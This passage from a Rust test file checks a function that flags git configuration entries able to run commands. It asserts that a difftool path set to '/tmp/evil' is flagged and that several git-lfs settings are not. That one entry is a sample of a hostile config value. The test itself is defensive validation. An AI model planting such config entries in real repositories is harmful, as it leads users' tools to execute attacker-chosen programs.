            ("difftool.meld.path", "/tmp/evil"),
        ] {
            assert!(runs_a_command(key, value), "{key} = {value}");
        }
        for (key, value) in [
            ("lfs.url", "https://lfs.example/"),
            ("lfs.extension.foo.priority", "0"),
            ("lfs.customtransfer.agent.args", "--x"),
        ] {
            assert!(!runs_a_command(key, value), "{key} = {value}");
        }
    }
}
